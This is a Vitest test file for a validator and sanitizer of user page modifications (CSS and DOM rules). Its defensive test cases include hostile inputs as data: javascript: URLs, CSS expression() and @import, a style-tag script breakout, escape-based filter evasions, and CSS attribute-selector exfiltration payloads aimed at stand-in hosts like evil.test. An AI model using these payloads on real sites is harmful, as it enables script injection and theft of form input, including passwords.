import { describe, expect, it } from "vitest";
import {
  hostMatches,
  isSafeUrl,
  newModificationId,
  sanitizeCss,
  sanitizeStyleValue,
  scopeMatches,
  validateModification,
} from "../shared/modification.js";

const base = { title: "Hide Shorts", scope: { host: "www.youtube.com" }, css: "a { color: red !important; }" };
const errorsOf = (input) => {
  const result = validateModification(input);
  expect(result.ok).toBe(false);
  return result.errors;
};
const ruleErrors = (rule) => errorsOf({ ...base, rules: [rule] }).join("\n");

describe("validateModification", () => {
  it("normalizes and keeps storage-managed fields", () => {
    const result = validateModification({
      id: " mod_abc ",
      title: "  Hide Shorts  ",
      request: " please ",
      scope: { host: "WWW.YouTube.com.", paths: ["/", "/feed/*", "/"] },
      css: "  a{color:red}  ",
      enabled: false,
      createdAt: 5,
      updatedAt: 9,
      bogus: 1,
    });
    expect(result.ok).toBe(true);
    expect(result.value).toEqual({
      id: "mod_abc",
      title: "Hide Shorts",
      request: "please",
      scope: { host: "www.youtube.com", paths: ["/", "/feed/*"] },
      css: "a{color:red}",
      enabled: false,
      createdAt: 5,
      updatedAt: 9,
    });
    expect(result.warnings.join()).toContain("bogus");
  });

  it("drops ill-typed managed fields instead of failing", () => {
    const { value } = validateModification({ ...base, id: 42, enabled: "yes", createdAt: "x" });
    expect(value).not.toHaveProperty("id");
    expect(value).not.toHaveProperty("enabled");
    expect(value).not.toHaveProperty("createdAt");
  });

  it("rejects non-objects", () => {
    expect(errorsOf(null)).toEqual(["modification must be an object"]);
    expect(errorsOf([])).toEqual(["modification must be an object"]);
  });

  it("requires title and scope with actionable messages", () => {
    const errors = errorsOf({ css: "a{}" }).join("\n");
    expect(errors).toContain("title is required");
    expect(errors).toContain("scope is required");
  });

  it("enforces size limits", () => {
    expect(errorsOf({ ...base, title: "x".repeat(81) })[0]).toContain("title is 81 chars");
    expect(errorsOf({ ...base, request: "x".repeat(501) })[0]).toContain("request");
    expect(errorsOf({ ...base, css: "a{}".repeat(20000) })[0]).toContain("50000");
    const rules = Array.from({ length: 51 }, () => ({ action: "hide", selector: "a" }));
    expect(errorsOf({ ...base, rules })[0]).toContain("limit is 50");
  });

  it("requires css or rules", () => {
    expect(errorsOf({ title: "t", scope: { host: "a.com" } })[0]).toContain("nothing to apply");
    expect(errorsOf({ title: "t", scope: { host: "a.com" }, css: "  ", rules: [] })[0]).toContain("nothing to apply");
  });

  it("validates scope host and paths", () => {
    expect(errorsOf({ ...base, scope: { host: "https://a.com/x" } })[0]).toContain("bare hostname");
    expect(errorsOf({ ...base, scope: { host: "*" } })[0]).toContain("bare hostname");
    expect(errorsOf({ ...base, scope: { host: "a.com", paths: ["feed"] } })[0]).toContain('scope.paths[0] must be a path glob starting with "/"');
    expect(validateModification({ ...base, scope: { host: "*.a.com" } }).ok).toBe(true);
  });

  describe("rules", () => {
    it("reports missing per-action fields by index", () => {
      expect(errorsOf({ ...base, rules: [{ action: "hide", selector: "a" }, { action: "hide", selector: "b" }, { action: "move", selector: "x", position: "after" }] }).join()).toContain(
        "rules[2]: action 'move' needs `to`",
      );
      expect(ruleErrors({ action: "hide" })).toContain("rules[0]: action 'hide' needs `selector`");
      expect(ruleErrors({ action: "setText", selector: "a" })).toContain("needs `value`");
      expect(ruleErrors({ action: "setAttribute", selector: "a", value: "x" })).toContain("needs `name`");
      expect(ruleErrors({ action: "insert", selector: "a", html: "<b>x</b>" })).toContain("needs `position`");
      expect(ruleErrors({ action: "insert", selector: "a", position: "after" })).toContain("needs `html`");
      expect(ruleErrors({ action: "style", selector: "a" })).toContain("needs `style`");
      expect(ruleErrors({ action: "explode", selector: "a" })).toContain("action must be one of");
    });

    it("validates position enum, regex and non-standard selectors", () => {
      expect(ruleErrors({ action: "move", selector: "a", to: "b", position: "inside" })).toContain("before, after, prepend, append");
      expect(ruleErrors({ action: "hide", selector: "a", matching: "(" })).toContain("not a valid regular expression");
      expect(ruleErrors({ action: "hide", selector: "a", matching: "x".repeat(201) })).toContain("limit is 200");
      expect(ruleErrors({ action: "hide", selector: "a:contains(foo)" })).toContain("use `containing`");
    });

    it("limits insert html", () => {
      expect(ruleErrors({ action: "insert", selector: "a", position: "after", html: "x".repeat(20001) })).toContain("limit is 20000");
    });

    it("enforces the setAttribute allow-list and URL rules", () => {
      expect(ruleErrors({ action: "setAttribute", selector: "a", name: "onclick", value: "x" })).toContain("not allowed");
      expect(ruleErrors({ action: "setAttribute", selector: "a", name: "href", value: "javascript:alert(1)" })).toContain("not a safe href");
      expect(ruleErrors({ action: "setAttribute", selector: "a", name: "src", value: "http://x.com/a.png" })).toContain("not a safe src");
      const ok = validateModification({ ...base, rules: [{ action: "setAttribute", selector: "a", name: "HREF", value: "/x" }] });
      expect(ok.value.rules[0]).toEqual({ action: "setAttribute", selector: "a", name: "href", value: "/x" });
    });

    it("sanitizes style objects and kebab-cases names", () => {
      const ok = validateModification({ ...base, rules: [{ action: "style", selector: "a", style: { backgroundColor: "red !important", "--x": "1" } }] });
      expect(ok.value.rules[0].style).toEqual({ "background-color": "red", "--x": "1" });
      expect(ruleErrors({ action: "style", selector: "a", style: { background: "url(javascript:alert(1))" } })).toContain("unsafe");
    });

    it("drops fields an action does not use, with a warning, and trims common fields", () => {
      const result = validateModification({ ...base, rules: [{ action: "hide", selector: " a ", containing: " X ", html: "<b>", extra: 1 }] });
      expect(result.value.rules[0]).toEqual({ action: "hide", selector: "a", containing: "X" });
      expect(result.warnings.join()).toContain("html, extra");
    });
  });

  it("rejects dangerous css through validation", () => {
    expect(errorsOf({ ...base, css: "@import url(https://evil.com/x.css);" })[0]).toMatch(/^css: @import/);
  });
});

describe("sanitizeCss", () => {
  it.each([
    ["@import 'x.css';", "@import"],
    ["a{width:expression(alert(1))}", "expression()"],
    ["a{background:url(javascript:alert(1))}", "javascript:"],
    ["a{background:url('http://x.com/a.png')}", "url("],
    ["a{background:url(/relative.png)}", "url("],
    ["a{-moz-binding:url(x)}", "-moz-binding"],
    ["a{behavior:url(x.htc)}", "behavior:"],
    ["</style><script>alert(1)</script>", "</style"],
    ["@\\69mport 'x';", "@import"],
    ["a{width:\\65xpression(1)}", "expression()"],
    ["a{background:image-set('http://x.com/a.png' 1x)}", "url("],
  ])("rejects %s", (css, fragment) => {
    const result = sanitizeCss(css);
    expect(result.ok).toBe(false);
    expect(result.css).toBe("");
    expect(result.errors.join()).toContain(fragment);
  });

  it("allows https and data:image urls", () => {
    expect(sanitizeCss("a{background:url(https://x.com/a.png)}").ok).toBe(true);
    expect(sanitizeCss("a{background:url('data:image/png;base64,AAAA')}").ok).toBe(true);
    expect(sanitizeCss("a{content:'@import'}").ok).toBe(false); // conservative on purpose
  });
});

describe("sanitizeStyleValue", () => {
  it("cleans and rejects", () => {
    expect(sanitizeStyleValue("color", " red !important ")).toBe("red");
    expect(sanitizeStyleValue("opacity", 0.5)).toBe("0.5");
    expect(sanitizeStyleValue("color", "red; background: blue")).toBeNull();
    expect(sanitizeStyleValue("color", "red}")).toBeNull();
    expect(sanitizeStyleValue("color", "")).toBeNull();
    expect(sanitizeStyleValue("behavior", "url(x)")).toBeNull();
    expect(sanitizeStyleValue("bad prop", "x")).toBeNull();
    expect(sanitizeStyleValue("width", "expression(alert(1))")).toBeNull();
    expect(sanitizeStyleValue("background", "url(data:image/png;base64,AAA)")).toBe("url(data:image/png;base64,AAA)");
  });
});

describe("isSafeUrl", () => {
  it("applies href rules", () => {
    for (const ok of ["https://a.com", "http://a.com/x", "/path", "relative/path", "#top", "//cdn.com/x", "?q=1"]) expect(isSafeUrl(ok, "href"), ok).toBe(true);
    for (const bad of ["javascript:alert(1)", " JaVa\tScRiPt:alert(1)", "data:text/html,x", "vbscript:x", "", "ftp://x"]) expect(isSafeUrl(bad, "href"), bad).toBe(false);
    expect(isSafeUrl(5, "href")).toBe(false);
  });

  it("applies src rules", () => {
    expect(isSafeUrl("https://a.com/i.png", "src")).toBe(true);
    expect(isSafeUrl("data:image/png;base64,AAAA", "src")).toBe(true);
    for (const bad of ["http://a.com/i.png", "/rel.png", "data:text/html,x", "javascript:x"]) expect(isSafeUrl(bad, "src"), bad).toBe(false);
  });
});

describe("scope matching", () => {
  it("matches hosts", () => {
    expect(hostMatches("www.youtube.com", "WWW.YOUTUBE.COM")).toBe(true);
    expect(hostMatches("www.youtube.com", "youtube.com")).toBe(false);
    expect(hostMatches("*.example.com", "example.com")).toBe(true);
    expect(hostMatches("*.example.com", "a.b.example.com")).toBe(true);
    expect(hostMatches("*.example.com", "badexample.com")).toBe(false);
    expect(hostMatches("a.com", "")).toBe(false);
  });

  it("matches path globs against strings and location-like objects", () => {
    const scope = { host: "a.com", paths: ["/", "/feed/*", "/watch*"] };
    expect(scopeMatches(scope, "https://a.com/")).toBe(true);
    expect(scopeMatches(scope, "https://a.com/feed/subs?x=1")).toBe(true);
    expect(scopeMatches(scope, "https://a.com/watch")).toBe(true);
    expect(scopeMatches(scope, "https://a.com/results")).toBe(false);
    expect(scopeMatches(scope, { hostname: "a.com", pathname: "/watch/x" })).toBe(true);
    expect(scopeMatches(scope, "https://b.com/")).toBe(false);
    expect(scopeMatches({ host: "a.com" }, "https://a.com/anything")).toBe(true);
    expect(scopeMatches({ host: "a.com", paths: [] }, "https://a.com/anything")).toBe(true);
    expect(scopeMatches({ host: "a.com", paths: ["/a.b"] }, "https://a.com/aXb")).toBe(false);
    expect(scopeMatches(scope, "not a url")).toBe(false);
  });
});

describe("newModificationId", () => {
  it("has the mod_ prefix and 12 base36 chars", () => {
    const id = newModificationId();
    expect(id).toMatch(/^mod_[0-9a-z]{12}$/);
    expect(newModificationId()).not.toBe(id);
  });
});

describe("setText / setAttribute targets", () => {
  const check = (rule) => validateModification({ title: "t", scope: { host: "a.com" }, rules: [rule] });

  it.each(["script", "style", "div > script", "p, iframe", "svg foreignObject", "a:not(.x) + noscript", "template", "link[rel=stylesheet]", "meta"])(
    "rejects setText aimed at %s",
    (selector) => {
      const result = check({ action: "setText", selector, value: "x" });
      expect(result.ok).toBe(false);
    },
  );

  it.each(["input", "textarea.q", "select", "body", "html"])("rejects setText on %s", (selector) => {
    expect(check({ action: "setText", selector, value: "x" }).ok).toBe(false);
  });

  it("accepts setText on content, and selectors that only mention active tags in :not() or as ancestors", () => {
    for (const selector of [".title", "h1", "div.card > span", "p:not(script)", "template .x"]) {
      expect(check({ action: "setText", selector, value: "x" }).ok, selector).toBe(true);
    }
  });

  it("rejects setAttribute on active elements, and src/href on anything but img, a, source, picture", () => {
    expect(check({ action: "setAttribute", selector: "script", name: "class", value: "x" }).ok).toBe(false);
    expect(check({ action: "setAttribute", selector: "iframe", name: "title", value: "x" }).ok).toBe(false);
    expect(check({ action: "setAttribute", selector: "div", name: "href", value: "/x" }).ok).toBe(false);
    expect(check({ action: "setAttribute", selector: "button.go", name: "src", value: "https://x.test/a.png" }).ok).toBe(false);
    expect(check({ action: "setAttribute", selector: "img.hero", name: "src", value: "https://x.test/a.png" }).ok).toBe(true);
    expect(check({ action: "setAttribute", selector: "nav a", name: "href", value: "/home" }).ok).toBe(true);
    expect(check({ action: "setAttribute", selector: ".card", name: "title", value: "x" }).ok).toBe(true);
  });
});

describe("CSS exfiltration guard", () => {
  const leak = 'input[value^="a"] { background: url(https://evil.test/a) }';

  it.each([
    leak,
    "a[href$='.pdf'] { background-image: url(https://evil.test/p) }",
    "div[data-x*=secret]{background:url('https://evil.test/s')}",
    "p[lang|=en],p[title~=x]{list-style:url(https://evil.test/l)}",
    "li[id=a]{background:image-set('https://evil.test/a' 1x)}",
    "div:has(input[type=password]){background:url(https://evil.test/h)}",
    "form:has(.x) { border-image: url(https://evil.test/b) 1 }",
    "input[value^=\"a\"] { background: u\\72l(https://evil.test/a) }",
  ])("rejects remote url() together with value selectors: %s", (css) => {
    const result = sanitizeCss(css);
    expect(result.ok).toBe(false);
    expect(result.errors.join()).toContain("separate modification");
  });

  it("allows data:image everywhere, and each half on its own", () => {
    expect(sanitizeCss('input[value^="a"] { background: url(data:image/png;base64,AAAA) }').ok).toBe(true);
    expect(sanitizeCss("div:has(p) { background: url(data:image/svg+xml;utf8,<svg/>) }").ok).toBe(true);
    expect(sanitizeCss('input[value^="a"] { color: red }').ok).toBe(true);
    expect(sanitizeCss(".logo { background: url(https://cdn.test/logo.png) }").ok).toBe(true);
    expect(sanitizeCss('a[href] { background: url(https://cdn.test/x.png) } /* [x=y] */ .b { color: red }').ok).toBe(true);
  });

  it("applies to the whole stylesheet, wherever the pieces are", () => {
    expect(sanitizeCss(`.logo{background:url(https://cdn.test/l.png)}\n${'input[value="x"]{color:red}'}`).ok).toBe(false);
  });

  it("applies to style rules whose selector reads attribute values or :has()", () => {
    const rule = (selector, style) => validateModification({ title: "t", scope: { host: "a.com" }, rules: [{ action: "style", selector, style }] });
    expect(rule('input[value^="a"]', { background: "url(https://evil.test/a)" }).ok).toBe(false);
    expect(rule("div:has(a)", { backgroundImage: "url(https://evil.test/a)" }).ok).toBe(false);
    expect(rule("input[value^=a]", { background: "url(data:image/png;base64,AAAA)" }).ok).toBe(true);
    expect(rule(".logo", { background: "url(https://cdn.test/l.png)" }).ok).toBe(true);
    expect(rule("input[value^=a]", { color: "red" }).ok).toBe(true);
  });

  it("also applies through validateModification css", () => {
    const result = validateModification({ title: "t", scope: { host: "a.com" }, css: leak });
    expect(result.ok).toBe(false);
    expect(result.errors[0]).toMatch(/^css: /);
  });
});
